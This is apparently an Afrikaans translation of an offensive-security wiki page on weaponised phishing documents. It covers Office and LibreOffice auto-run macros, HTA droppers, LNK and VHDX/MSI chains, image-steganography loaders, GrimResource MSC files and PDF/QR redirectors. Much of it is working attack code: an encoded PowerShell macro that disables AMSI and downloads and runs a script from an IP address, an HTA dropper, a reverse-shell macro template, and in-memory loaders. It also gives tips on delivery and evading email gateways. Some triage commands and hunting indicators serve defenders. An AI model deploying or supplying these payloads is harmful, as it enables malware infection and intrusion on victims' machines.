# <span class="translation-source-anchor" id="phishing-files--documents"></span>Uitvissinglêers en -dokumente

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Office-dokumente

Microsoft Word valideer lêerdata voordat ’n lêer oopgemaak word. Datavalidering vind plaas deur die datastruktuur teen die OfficeOpenXML-standaard te identifiseer. As daar tydens die identifisering van die datastruktuur ’n fout voorkom, sal die lêer wat ontleed word nie oopgemaak word nie.

Word-lêers wat makro’s bevat, gebruik gewoonlik die `.docm`-uitbreiding. Dit is egter moontlik om die lêer se uitbreiding te verander en die lêer te hernoem, terwyl dit steeds makro-uitvoervermoëns behou.\
’n RTF-lêer ondersteun byvoorbeeld nie makro’s nie, volgens ontwerp, maar ’n DOCM-lêer wat na RTF hernoem is, sal deur Microsoft Word hanteer word en makro’s kan uitvoer.\
Dieselfde interne werking en meganismes geld vir al die sagteware in die Microsoft Office-suite (Excel, PowerPoint, ens.).

Jy kan die volgende opdrag gebruik om te kontroleer watter uitbreidings deur sommige Office-programme uitgevoer gaan word:

```bash
assoc | findstr /i "word excel powerp"
```

DOCX-lêers wat na ’n afgeleë sjabloon verwys (Lêer – Opsies – Byvoegings – Bestuur: Sjablone – Gaan) wat makro’s bevat, kan ook makro’s “uitvoer”.

### <span class="translation-source-anchor" id="external-image-load"></span>Laai eksterne prent

Gaan na: _Voeg in --> Vinnige dele --> Veld_\
_**Kategorieë**: Skakels en verwysings, **Veldname**: includePicture, en **Lêernaam of URL**:_ http://<ip>/whatever

![Office-dokumente - Laai eksterne prent: Gaan na: Voeg in -- Vinnige dele -- Veld](<../../images/image (155).png>)

Vir die ontleding van ’n ontvangde dokument eerder as om een te skep, sien [VBA-makro-ontleding: rommelkode en UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Makro-agterdeur

Dit is moontlik om makro’s te gebruik om willekeurige kode vanuit die dokument uit te voer.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Outolaai-funksies

Hoe meer algemeen dit voorkom, hoe groter is die kans dat die AV dit sal opspoor.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Voorbeelde van makrokode

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` met loonfragmenten in selle

’n `.xlsm`-makro kan ’n geënkodeerde uitvoerbare lêer in werkblad selle hou eerder as in die VBA-bron. In die gerapporteerde voorbeeld roep `Workbook_Open` ’n roetine aan wat Base64 vanaf `Sheets("Sheet 1").Range("D11")` afwaarts aaneenlas totdat dit ’n leë sel bereik, dit dekodeer, dit onder `%ProgramData%` skryf en dit begin. Die makro moet geaktiveer wees of toegelaat word om outomaties te loop; die uittreksel wys slegs selrekonstruksie, nie die dekoderings- en lêerskryfhulpfunksies nie.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

Die gerapporteerde roetine skryf en begin die lêer slegs wanneer `Dir(payload) = ""`. As daardie pad reeds bestaan, slaan dit albei handelinge by daaropvolgende oopmaak oor.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Verwyder metadata handmatig

Gaan na **Lêer > Inligting > Inspekteer dokument > Inspekteer dokument**, wat die dokumentinspekteur sal oopmaak. Klik op **Inspekteer** en dan op **Verwyder alles** langs **Dokumenteienskappe en persoonlike inligting**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Doc-uitbreiding

Wanneer jy klaar is, kies die aftreklys **Stoor as tipe** en verander die formaat van **`.docx`** na **Word 97-2003 `.doc`**.\
Doen dit omdat jy **nie makro’s binne ’n `.docx` kan stoor nie** en daar ’n **stigma** **rondom** die makro-geaktiveerde **`.docm`** -uitbreiding is (bv. die kleinkiekie-ikoon het ’n groot `!` en sommige web-/e-pospoorthekke blokkeer dit heeltemal). Daarom is hierdie **verouderde `.doc`-uitbreiding die beste kompromie**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Kwaadwillige makrogenerators

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Mitiese Makrogenerator**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>LibreOffice ODT-outomatiese makro’s (Basic)

LibreOffice Writer-dokumente kan Basic-makro’s insluit en dit outomaties laat loop wanneer die lêer oopgemaak word deur die makro aan die **Open Document** -gebeurtenis te koppel (Tools → Customize → Events → Open Document → Macro…).<sup>[[1]](#references)</sup> ’n Eenvoudige terugwaartse-dop-makro lyk só:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Let op die dubbele aanhalingstekens (`""`) binne die string – LibreOffice Basic gebruik dit om letterlike aanhalingstekens te ontsnap, sodat loonvragte wat eindig op `...==""")` sowel die binneste opdrag as die Shell-argument gebalanseerd hou.

Wenke vir aflewering:

- Stoor as `.odt` en koppel die makro aan die dokumentgebeurtenis sodat dit onmiddellik loop wanneer die dokument oopgemaak word.
- Wanneer jy e-pos met `swaks` stuur, gebruik `--attach @resume.odt` (die `@` is nodig sodat die lêerinhoud, en nie die lêernaamstring nie, as die aanhegsel gestuur word). Dit is noodsaaklik wanneer jy misbruik maak van SMTP-bedieners wat willekeurige `RCPT TO`-ontvangers sonder validering aanvaar.

## <span class="translation-source-anchor" id="hta-files"></span>HTA-lêers

’n HTA is ’n Windows-program wat **HTML en skripttale (soos VBScript en JScript) kombineer**. Dit genereer die gebruikerskoppelvlak en loop as ’n “volledig vertroude” toepassing, sonder die beperkings van ’n blaaier se sekuriteitsmodel.

’n HTA word uitgevoer met **`mshta.exe`**, wat gewoonlik saam met **Internet Explorer** **geïnstalleer** word, wat **`mshta` van IE afhanklik maak**. As dit dus verwyder is, sal HTA’s nie uitgevoer kan word nie.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Vervalste aanhegselskaarte in HTML-e-pos

’n HTML-e-pos kan ’n e-posdiensverskaffer se oorspronklike voorskoukaart vir aanhegsels naboots in plaas daarvan om ’n werklike aanhegsel te bevat. Talos het ’n Gmail-kaart waargeneem wat uit vier Base64-gekodeerde, ingeslote PNG-MIME-dele herbou is. Die volledige visuele element is in een anker toegedraai, en ’n ontvangerwaarde in `?m=<target-id>` het opsporing per ontvanger moontlik gemaak. Die skakel het met `//` begin, eerder as `http://` of `https://`; blaaiers los dié protokolrelatiewe vorm op, maar URL-onttrekkers wat slegs volledig gekwalifiseerde URL’s herken, kan dit miskyk.<sup>[[11]](#references)</sup>

Inspekteer tydens ontleding die rou MIME in plaas daarvan om die weergegewe aanhegsellys te vertrou. Herbou hoe die ingeslote beelddele die visuele kaart vorm, identifiseer die omringende anker en normaliseer protokolrelatiewe `href`-waardes voordat URL’s onttrek word.<sup>[[11]](#references)</sup>

Vir toetsing van vervalsing van die sender in die koevert-/kopskrif en DMARC-belyning, sien [Teenmaatreëls vir SMTP-posvervalsing](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Dwing NTLM-verifikasie af

Daar is verskeie maniere om NTLM-verifikasie **op afstand af te dwing**; jy kan byvoorbeeld **onsigbare beelde** by e-posse of HTML voeg waartoe die gebruiker toegang sal kry (selfs HTTP MitM?). Of stuur die slagoffer die **adres van lêers** wat ’n **verifikasie** sal **aktiveer** bloot deur **die vouer oop te maak.**

**Kyk na hierdie idees en meer op die volgende bladsye:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM-aflos

Moenie vergeet nie: jy kan nie net die hash of die verifikasie steel nie, maar ook **NTLM-relay-aanvalle uitvoer**:

- [**NTLM-relay-aanvalle**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (NTLM-relay na sertifikate)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>LNK na `ftp.exe`-plaaslike-opdrag-stadiëring

’n Kortpad kan `ftp.exe -s:icon.ico` begin met ’n teksopdraglêer wat deur ’n beeldlêeruitbreiding vermom word.<sup>[[12]](#references)</sup> Die `-s:`-opsie lees plaaslike FTP-opdragte; op Windows 8 en later, moet daardie lêer UTF-8-geënkodeer wees.<sup>[[13]](#references)</sup> ’n Reël wat met `!` begin, voer ’n plaaslike opdrag deur `cmd /c` uit, sonder om daardie opdrag na ’n FTP-bediener te stuur. ’n FTP-verbinding is nie nodig vir hierdie plaaslike uitvoeringsroete nie.<sup>[[14]](#references)</sup> In die gerapporteerde ketting het die FTP-skrip ’n tweede opdraglêer bereik. Die volledige `!`-reël is belangrik: `!more res.ico` alleen vertoon die lêer, terwyl ’n pyp na `cmd` die inhoud daarvan uitvoer.<sup>[[12]](#references)[[14]](#references)</sup>

Dieselfde ketting het ’n herhalende taak gebruik om ’n skryfbare opdraglêer weer te lees, eerder as om vir elke opdatering ’n nuwe uitvoerbare lêer te installeer. Die taakaksie was `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`; die lêer het ’n opdrag bevat wat instruksies gaan haal het wanneer dit uitgevoer is. ’n Verwante variant het ’n vervangende opdraglêer afgelaai voordat ’n geskeduleerde uitvoering plaasgevind het. Die lêer moet teenwoordig en leesbaar wees wanneer die taak geaktiveer word; `conhost` verhef nie die taak bo die ingestelde gebruiker se toegangstoken nie.<sup>[[12]](#references)</sup> Sien [uitvoering van geskeduleerde take](../../windows-hardening/lateral-movement/atexec.md) vir meer oor taakmeganika.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>VHDX-kortpad met versteekte MSI en lokdokument

’n Gemonteerde VHDX kan ’n sigbare LNK wys terwyl ’n MSI en ’n loksigblad in dieselfde volume versteek bly. In die gerapporteerde ketting het die LNK `cmd.exe /c Visa_Details.msi & Attachment-2.xls` gebruik. Die `&`-skeidingsteken maak die lokdokument oop, selfs al misluk die installeerderopdrag; die opening van die dokument bewys nie dat die installasie suksesvol was nie. Dit is ’n afleweringsvariant van [MSI-uitvoering van ’n pasgemaakte aksie](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), nie op sigself ’n MSI-voorregteverhoging nie.<sup>[[12]](#references)</sup>

Vir hierdie MSI kombineer `CustomAction.Type` **194** ’n EXE wat in die `Binary`-tabel gestoor is (**2**) met vlae vir ignoreer-terugkeerkode (**64**) en asinkrone uitvoering (**128**). Die kombinasie **64 + 128** beteken dat Windows Installer nie wag totdat die EXE klaar is nie; die 128-vlag alleen sou aan die einde van die volgorde wag.<sup>[[15]](#references)[[16]](#references)</sup> Gaan die aksie se `Source` teen die `Binary`-tabel na, asook die plasing daarvan in `InstallExecuteSequence`, voordat uitvoering aan daardie ingebedde EXE toegeskryf word.<sup>[[12]](#references)[[15]](#references)</sup> ’n [WebDAV-UNC-pad kan ’n afgeleë MSI aflewer](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), maar dit is ’n ander beginpunt.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>LNK-laaiers + ZIP-ingebedde loonvragte (lêerlose ketting)

Uiters doeltreffende veldtogte lewer ’n ZIP-lêer wat twee wettige lokdokumente (PDF/DOCX) en ’n kwaadwillige .lnk bevat. Die slenter is dat die werklike PowerShell-laaier ná ’n unieke merker in die rou grepe van die ZIP-lêer gestoor is, en dat die .lnk dit uithaal en volledig in die geheue laat loop.<sup>[[2]](#references)</sup>

Tipiese vloei wat deur die .lnk PowerShell-eenreëlopdrag geïmplementeer word:

1) Soek die oorspronklike ZIP-lêer in algemene paaie: Desktop, Downloads, Documents, %TEMP%, %ProgramData% en die ouergids van die huidige werkgids.
2) Lees die ZIP-grepe en soek ’n hardgekodeerde merker (bv. xFIQCV). Alles ná die merker is die ingebedde PowerShell-loonvrag.
3) Kopieer die ZIP-lêer na %ProgramData%, pak dit daar uit en maak die lokdokument .docx oop om die indruk van wettigheid te skep.
4) Omseil AMSI vir die huidige proses: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Deobfuskeer die volgende stadium (bv. verwyder alle #-tekens) en voer dit in die geheue uit.

Voorbeeld van ’n PowerShell-raamwerk om die ingebedde stadium uit te haal en te laat loop:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Notas
- Aflewering maak dikwels misbruik van subdomeine van betroubare PaaS-dienste (bv. *.herokuapp.com) en kan loonvragte beperk (dien onskadelike ZIP-lêers op grond van IP/UA).
- Die volgende stadium dekripteer dikwels base64/XOR-skelkode en voer dit via Reflection.Emit + VirtualAlloc uit om skyfspore te beperk.

Volharding wat in dieselfde ketting gebruik word
- COM-TypeLib-kaping van die Microsoft Web Browser-beheer sodat IE/Explorer, of enige toepassing wat dit insluit, die loonvrag outomaties herbegin.<sup>[[2]](#references)[[4]](#references)</sup> Sien besonderhede en gereed-vir-gebruik-opdragte hier:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- ZIP-lêers met die ASCII-merkerstring (bv. xFIQCV) wat aan die argiefdata geheg is.
- .lnk wat ouer-/gebruikersvouers deursoek om die ZIP-lêer te vind en ’n lokdokument oop te maak.
- AMSI-peutery via `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Langdurige besigheids-e-posdrade wat eindig met skakels wat onder vertroude PaaS-domeine gehuisves word.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>LNK-stadiëring met lokdokument eerste → volharding via geskeduleerde taak → vertroude CPL-sylaai

Nog ’n herhalende patroon is ’n **dokumentnabootsende `.lnk`** wat onmiddellik ’n onskadelike lokdokument oopmaak terwyl dit die werklike ketting in die agtergrond voorberei.<sup>[[3]](#references)</sup>

Waargenome werkvloei:
1. Die kortpad **doen hom as ’n PDF voor** en gebruik `conhost.exe` of ’n soortgelyke tussenganger om ’n geobfuskeerde PowerShell-aflaaier te begin.
2. Die PowerShell-fragmenteer ooglopende tekens (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), sodat eenvoudige opsporing wat na `iwr`, `gci`, `ren`, `cpi` of `schtasks` soek, die opdrag mis.
3. Die stager laai die **lokdokument eerste af**, maak dit vir die slagoffer oop en bou dan die kwaadwillige lêers op die agtergrond saam.
4. Loëers kan met **rommeluitbreidings** geskryf word en daarna hernoem word deur vulkarakters te verwyder, wat die verskyning van duidelike `.exe` / `.cpl`-artefakte vertraag.
5. Volharding word bewerkstellig met ’n **geskeduleerde taak op minuutbasis** wat ’n vertroude gasheerbinêre lêer vanaf ’n pad skoonmaakbaar deur ’n gebruiker begin.

Minimale leidrade om volgens hierdie patroon te soek:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

’n Nuttige tussenstap-uitleg om te herken, is:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` of `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Waarom die tweede stadium ongemerk bly

In die Rapid7-gevallestudie het die geskeduleerde taak herhaaldelik **`Fondue.exe`** vanaf `C:\Users\Public\` begin. Omdat **`APPWIZ.cpl`** langsaan geplaas is en **`RunFODW`** uitgevoer het, het die vertroude Microsoft-binêre lêer die aanvaller se CPL gelaai in plaas van die wettige stelselkopie.

Die CPL doen dan die volgende:
- Lees ’n **AES-256-CBC** -blob vanaf `C:\Windows\Tasks\editor.dat`
- Ontsyfer dit deur middel van **Windows CNG / `bcrypt.dll`**
- Ken uitvoerbare geheue toe en kopieer die ontsyferde dopkode
- Voer dit indirek uit deur die dopkodewyser as die terugroepfunksie vir **`EnumUILanguagesW`** deur te gee

Dit is die moeite werd om afsonderlik na daardie laaste stap te soek: wanware vermy dikwels ’n direkte sprong soos `((void(*)())buf)()` en misbruik eerder ’n **wettige WinAPI-funksie wat ’n terugroepfunksie aanvaar** om uitvoering oor te dra.

Die ontsyferde loër in hierdie veldtog was **Donut** -dopkode, wat daarna die finale PE volledig in die geheue gekarteer en **AMSI/WLDP/ETW** in die huidige proses reggemaak het voordat dit uitvoering oorgedra het. Raadpleeg die volgende vir meer besonderhede oor sylaai en naverwerking in die geheue:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Praktiese soekpunte:
- `.lnk` wat `powershell.exe` of `conhost.exe` begin, gevolg deur ’n sigbare dokument as lokmiddel.
- Kortstondige aflaaie na **`C:\Users\Public\`** , gevolg deur onmiddellike hernoemings vanaf onsinnige uitbreidings.
- Geskeduleerde take met onopvallende name soos `GoogleErrorReport` wat vanaf **gidse skryfbaar deur gebruikers** uitgevoer word.
- Vertroude binêre lêers wat **`.cpl` / `.dll`** -lêers vanaf dieselfde nie-stelselgids laai.
- Base64-teksblobs wat in **`C:\Windows\Tasks\`** geskryf en daarna deur die sy-gelaaide module gelees word.

Vir direkte afstands-appletlaai in plaas van plaaslike CPL-sylaai, sien [Beheerpaneel-applette oor WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Steganografie-afgebakende loonvragte in beelde (PowerShell-tussenlaaier)

Onlangse laaierkettings lewer ’n versluierde JavaScript/VBS af wat ’n Base64-PowerShell-tussenlaaier dekodeer en uitvoer. Daardie tussenlaaier laai ’n beeld af (dikwels ’n GIF) wat ’n Base64-gekodeerde .NET-DLL bevat, versteek as gewone teks tussen unieke begin- en eindmerkers. Die skrip soek vir hierdie skeidingstekens (voorbeelde wat in die praktyk gesien is: «<<sudo_png>> … <<sudo_odt>>>»), onttrek die teks daartussen, dekodeer dit met Base64 na grepe, laai die samestelling in die geheue en roep ’n bekende toegangspuntmetode met die C2-URL aan.<sup>[[5]](#references)</sup>

Werkvloei
- Fase 1: Geargiveerde JS/VBS-dropper → dekodeer ingebedde Base64 → begin PowerShell-stager met -nop -w hidden -ep bypass.
- Fase 2: PowerShell-stager → laai ’n prent af, kerf marker-afgebakende Base64 uit, laai die .NET-DLL in die geheue en roep sy metode aan (bv. VAI), met die C2-URL en opsies as argumente.
- Fase 3: Die laaier haal die finale loonvrag op en spuit dit gewoonlik via prosesuitholling in ’n vertroude binêre lêer in (gewoonlik MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Lees hier meer oor prosesuitholling en die uitvoering van gevolmagtigde prosesse via vertroude nutsprogramme:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

PowerShell-voorbeeld om ’n DLL uit ’n prent te kerf en ’n .NET-metode in die geheue aan te roep:

<details>
<summary>PowerShell-stego-loonvragonttrekker en -laaier</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Notas
- Dit is ATT&CK T1027.003 (steganografie/merkerverskuiling).<sup>[[6]](#references)</sup> Merkers verskil tussen veldtogte.
- AMSI/ETW-omseiling en string-deobfuskasie word gewoonlik toegepas voordat die samestelling gelaai word.
- Opsporing: skandeer afgelaaide prente vir bekende skeidingstekens; identifiseer PowerShell-prosesse wat toegang tot prente verkry en onmiddellik Base64-blokke dekodeer.

Sien ook stego-nutsmiddels en kerftegnieke:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>JS/VBS-droppers → Base64-PowerShell-stager

’n Gereelde aanvanklike fase is ’n klein, sterk verdoeselde `.js`- of `.vbs`-lêer wat binne ’n argief afgelewer word. Die enigste doel daarvan is om ’n ingebedde Base64-string te dekodeer en PowerShell met `-nop -w hidden -ep bypass` te begin om die volgende fase oor HTTPS aan die gang te sit.<sup>[[5]](#references)</sup>

Skematiese logika (abstrak):
- Lees die inhoud van die eie lêer
- Vind ’n Base64-blok tussen rommelstringe
- Dekodeer na ASCII-PowerShell
- Voer uit met `wscript.exe`/`cscript.exe` wat `powershell.exe` aanroep

Opsporingsaanwysers
- Geargiveerde JS/VBS-aanhegsels wat `powershell.exe` begin, met `-enc`/`FromBase64String` op die opdragreël.
- `wscript.exe` wat `powershell.exe -nop -w hidden` vanaf tydelike gebruikersgidse begin.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>MSC-dokumente as uitvoeringshouers (GrimResource)

Microsoft Management Console-lêers (`.msc`) is XML-konsoledefinisies wat gewoonlik met `mmc.exe` oopgemaak word. **GrimResource** bewapen ’n `StringTable`-verwysing na ’n `apds.dll`-hulpbron wat ’n ou XSS-primitief bevat, sodat JavaScript binne `mmc.exe` loop wanneer ’n gebruiker die aangepaste konsole oopmaak. Waargenome voorbeelde het `transformNode`-gebaseerde verduistering met **DotNetToJScript** gekombineer om ’n .NET-loonvrag te instansieer sonder die gewone Office-makropad.<sup>[[9]](#references)</sup>

Behandel ’n onbetroubare MSC vir statiese triage as teks en **moenie** daarop dubbelklik nie:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Belangrike looptyd-aanwysers is `mmc.exe` wat die CLR- of skrifkomponente laai, netwerkverbindings skep, of `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` of ’n onverwagte uitvoerbare lêer begin. Die formaat is legitiem, dus behoort opsporing **oorsprong + verdagte XML-/skrifinhoud + `mmc.exe`-gedrag** met mekaar te korreleer eerder as om elke MSC te blokkeer.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF-/QR-herleiers en loonvragbeheer

’n PDF het nie ’n uitbuiting nodig om nuttig te wees nie. Onlangse veldtogte plaas ’n **QR-kode of gewone skakel** in ’n dokument wat onskuldig lyk, stuur die blaaiersessie verby poskontroles en pas die bestemming met die ontvanger se adres aan. Microsoft het PDF’s uit 2025 gedokumenteer waarvan die QR-URL’s uniek per ontvanger was en na RaccoonO365-infrastruktuur vir die oes van aanmeldbesonderhede gelei het; ’n parallelle ketting het IP-/omgewingsbeheer gebruik om ’n JavaScript-/MSI-pad aan geselekteerde besoekers te lewer, maar ’n onskuldige PDF aan skandeerders of kliënte wat nie toegelaat is nie.<sup>[[10]](#references)</sup>

Triageer beide PDF-handelinge en QR-kodes soos weergegee. ’n QR-kode kan as vektorgrafika geteken wees eerder as as ’n onttrekbare beeld gestoor word, dus rasteriseer elke bladsy benewens die onttrekking van ingebedde beelde:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Ondersoek gedekodeerde bestemmings en herleidings vanaf ’n geïsoleerde ontledingstelsel sonder om aan te meld. Nuttige soekkenmerke sluit in PDF’s met slegs ’n QR-kode en byna leë posinhoud, die ontvanger se e-posadres wat in ’n navraagparameter ingebed is, verskeie herleidings deur betroubare gasheerdienste, en inhoud wat verskil na gelang van IP, geoligging, koekies, verwysingsbladsy of gebruikersagent. Vergelyk versoeke met beheerde profiele, want ’n enkele sandkaskontrole kan net die lokmiddel ontvang.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Windows-lêers om NTLM-hashes te steel

